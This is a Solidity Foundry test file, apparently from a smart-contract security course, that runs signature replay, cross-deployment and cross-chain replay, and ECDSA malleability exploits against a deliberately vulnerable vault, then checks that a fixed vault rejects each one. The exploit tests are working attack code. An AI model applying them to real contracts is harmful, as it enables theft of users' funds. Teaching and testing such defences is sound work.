// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {MockERC20} from "../../src/common/MockERC20.sol";
import {VulnerableSigVault} from "../../src/05-signature-replay/VulnerableSigVault.sol";
import {FixedSigVault} from "../../src/05-signature-replay/FixedSigVault.sol";

contract SignatureReplayTest is Test {
    MockERC20 internal token;
    uint256 internal alicePk = 0xA11CE; // test-only key, never used on a real network
    address internal alice;
    address internal bob = makeAddr("bob"); // receives a legit 100-token payment, then replays it

    function setUp() public {
        alice = vm.addr(alicePk);
        token = new MockERC20("Token", "TKN", 18);
        token.mint(alice, 2_000 ether);
    }

    function _deposit(address vault, uint256 amount) internal {
        vm.startPrank(alice);
        token.approve(vault, amount);
        VulnerableSigVault(vault).deposit(amount); // same selector on both vaults
        vm.stopPrank();
    }

    function _signVulnerable(address to, uint256 amount) internal view returns (uint8 v, bytes32 r, bytes32 s) {
        bytes32 digest = keccak256(
            abi.encodePacked("\x19Ethereum Signed Message:\n32", keccak256(abi.encodePacked(alice, to, amount)))
        );
        return vm.sign(alicePk, digest);
    }

    function _signFixed(FixedSigVault vault, address to, uint256 amount, uint256 nonce, uint256 deadline)
        internal
        view
        returns (uint8 v, bytes32 r, bytes32 s)
    {
        bytes32 structHash = keccak256(abi.encode(vault.WITHDRAW_TYPEHASH(), alice, to, amount, nonce, deadline));
        return vm.sign(alicePk, keccak256(abi.encodePacked("\x19\x01", vault.DOMAIN_SEPARATOR(), structHash)));
    }

    // ---------------------------------------------------------------- vulnerable

    function test_exploit_sameContractReplay_drainsSigner() public {
        VulnerableSigVault vault = new VulnerableSigVault(token);
        _deposit(address(vault), 1_000 ether);

        // Alice signs ONE payment of 100 to Bob.
        (uint8 v, bytes32 r, bytes32 s) = _signVulnerable(bob, 100 ether);

        // Bob submits the same signature 10 times.
        vm.startPrank(bob);
        for (uint256 i; i < 10; ++i) {
            vault.withdrawWithSig(alice, bob, 100 ether, v, r, s);
        }
        vm.stopPrank();

        assertEq(token.balanceOf(bob), 1_000 ether, "bob got 10x the authorised amount");
        assertEq(vault.balanceOf(alice), 0, "alice drained");
    }

    function test_exploit_crossDeploymentAndCrossChainReplay() public {
        VulnerableSigVault vaultA = new VulnerableSigVault(token);
        VulnerableSigVault vaultB = new VulnerableSigVault(token); // e.g. a v2 deployment, or another chain
        _deposit(address(vaultA), 100 ether);
        _deposit(address(vaultB), 100 ether);

        (uint8 v, bytes32 r, bytes32 s) = _signVulnerable(bob, 100 ether);
        vaultA.withdrawWithSig(alice, bob, 100 ether, v, r, s);

        // Signature intended for vault A is also valid on vault B, even after a chain-id change.
        vm.chainId(10);
        vaultB.withdrawWithSig(alice, bob, 100 ether, v, r, s);
        assertEq(token.balanceOf(bob), 200 ether);
    }

    function test_exploit_signatureMalleability_acceptsTwin() public {
        VulnerableSigVault vault = new VulnerableSigVault(token);
        _deposit(address(vault), 1_000 ether);
        (uint8 v, bytes32 r, bytes32 s) = _signVulnerable(bob, 100 ether);

        // (r, n - s, v ^ 1) recovers to the same signer: a "different" signature for the same
        // message. Any dedup scheme keyed on the signature bytes would be bypassed.
        uint256 n = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;
        bytes32 s2 = bytes32(n - uint256(s));
        uint8 v2 = v == 27 ? 28 : 27;
        vault.withdrawWithSig(alice, bob, 100 ether, v2, r, s2);
        assertEq(token.balanceOf(bob), 100 ether);
    }

    // ---------------------------------------------------------------- fixed

    function test_fix_replayReverts() public {
        FixedSigVault vault = new FixedSigVault(token);
        _deposit(address(vault), 1_000 ether);
        uint256 deadline = block.timestamp + 1 hours;
        (uint8 v, bytes32 r, bytes32 s) = _signFixed(vault, bob, 100 ether, 0, deadline);

        vault.withdrawWithSig(alice, bob, 100 ether, deadline, v, r, s);
        assertEq(token.balanceOf(bob), 100 ether);

        // Nonce is now 1: the old signature recovers to a different (garbage) address.
        vm.expectRevert(FixedSigVault.BadSignature.selector);
        vault.withdrawWithSig(alice, bob, 100 ether, deadline, v, r, s);
    }

    function test_fix_crossDeploymentAndCrossChainReplayReverts() public {
        FixedSigVault vaultA = new FixedSigVault(token);
        FixedSigVault vaultB = new FixedSigVault(token);
        _deposit(address(vaultA), 100 ether);
        _deposit(address(vaultB), 100 ether);
        uint256 deadline = block.timestamp + 1 hours;
        (uint8 v, bytes32 r, bytes32 s) = _signFixed(vaultA, bob, 100 ether, 0, deadline);

        vm.expectRevert(FixedSigVault.BadSignature.selector);
        vaultB.withdrawWithSig(alice, bob, 100 ether, deadline, v, r, s); // wrong verifyingContract

        vm.chainId(10);
        vm.expectRevert(FixedSigVault.BadSignature.selector);
        vaultA.withdrawWithSig(alice, bob, 100 ether, deadline, v, r, s); // wrong chainId
    }

    function test_fix_malleableAndExpiredRejected() public {
        FixedSigVault vault = new FixedSigVault(token);
        _deposit(address(vault), 1_000 ether);
        uint256 deadline = block.timestamp + 1 hours;
        (uint8 v, bytes32 r, bytes32 s) = _signFixed(vault, bob, 100 ether, 0, deadline);

        uint256 n = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;
        vm.expectRevert(FixedSigVault.BadSignature.selector);
        vault.withdrawWithSig(alice, bob, 100 ether, deadline, v == 27 ? 28 : 27, r, bytes32(n - uint256(s)));

        vm.warp(deadline + 1);
        vm.expectRevert(FixedSigVault.Expired.selector);
        vault.withdrawWithSig(alice, bob, 100 ether, deadline, v, r, s);
    }
}
